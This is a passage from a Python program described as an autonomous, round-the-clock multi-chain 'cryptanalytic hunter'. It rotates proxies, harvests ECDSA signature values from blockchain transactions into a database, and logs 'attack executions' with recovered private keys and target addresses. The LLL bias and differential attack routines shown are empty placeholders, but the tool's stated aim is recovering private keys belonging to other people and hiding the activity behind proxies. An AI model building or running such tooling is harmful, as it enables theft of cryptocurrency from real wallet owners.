                await asyncio.sleep(self.config['proxy_rotation']['rotation_interval'])
                
            except Exception as e:
                logger.error(f"Proxy rotation error: {e}")
                await asyncio.sleep(60)
                
    def create_hunting_session(self) -> int:
        """Create new hunting session record"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        cursor.execute("""
            INSERT INTO hunting_sessions (start_time, config, status)
            VALUES (?, ?, ?)
        """, (datetime.now().isoformat(), json.dumps(self.config), "active"))
        
        session_id = cursor.lastrowid
        conn.commit()
        conn.close()
        
        return session_id
        
    def close_hunting_session(self, session_id: int):
        """Close hunting session"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        cursor.execute("""
            UPDATE hunting_sessions 
            SET end_time = ?, stats = ?, status = ?
            WHERE id = ?
        """, (datetime.now().isoformat(), json.dumps(self.stats), "completed", session_id))
        
        conn.commit()
        conn.close()
        
    def store_signatures(self, session_id: int, blockchain: str, signatures: List[Dict]):
        """Store collected signatures"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        for sig in signatures:
            cursor.execute("""
                INSERT INTO signature_harvests 
                (session_id, blockchain, block_number, tx_hash, signature_r, signature_s, 
                 signature_v, message_hash, timestamp)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
            """, (
                session_id, blockchain, 
                sig.get('block_number', 0),
                sig.get('tx_hash', ''),
                sig.get('r', ''),
                sig.get('s', ''),
                sig.get('v', ''),
                sig.get('message_hash', ''),
                datetime.now().isoformat()
            ))
            
        conn.commit()
        conn.close()
        
    def store_attack_result(self, session_id: int, result: AttackResult):
        """Store attack execution result"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        cursor.execute("""
            INSERT INTO attack_executions 
            (session_id, blockchain, attack_type, success, private_key, confidence,
             signatures_used, execution_time, target_address, timestamp, additional_data)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        """, (
            session_id, result.blockchain, result.attack_type, result.success,
            result.private_key, result.confidence, result.signatures_used,
            result.execution_time, result.target_address, result.timestamp.isoformat() if hasattr(result.timestamp, 'isoformat') else str(result.timestamp),
            json.dumps(result.additional_data)
        ))
        
        conn.commit()
        conn.close()
        
    def signal_handler(self, signum, frame):
        """Handle shutdown signals gracefully"""
        logger.info(f"🛑 Received signal {signum}, shutting down gracefully...")
        self.running = False
        
    async def execute_lll_attack(self, blockchain: str, signatures: List[Dict]) -> Optional[AttackResult]:
        """Execute LLL bias attack (placeholder)"""
        return None
        
    async def execute_differential_attack(self, blockchain: str, signatures: List[Dict]) -> Optional[AttackResult]:
        """Execute differential attack (placeholder)"""
        return None

async def main():
    """Main entry point for autonomous hunter"""
    import argparse
    
    parser = argparse.ArgumentParser(description="Autonomous 24/7 Multi-Chain Cryptanalytic Hunter")
    parser.add_argument("--config", default="config/autonomous_config.json", help="Configuration file")
    parser.add_argument("--daemon", action="store_true", help="Run as daemon")
    
    args = parser.parse_args()
    
    # Ensure directories exist
    Path("logs").mkdir(exist_ok=True)
    Path("data").mkdir(exist_ok=True)
    Path("config").mkdir(exist_ok=True)
    
    hunter = AutonomousHunter(args.config)
    
    try:
        await hunter.start_hunting()
    except KeyboardInterrupt:
        logger.info("Hunter stopped by user")
    except Exception as e:
        logger.error(f"Hunter crashed: {e}")
        sys.exit(1)

if __name__ == "__main__":
    asyncio.run(main())
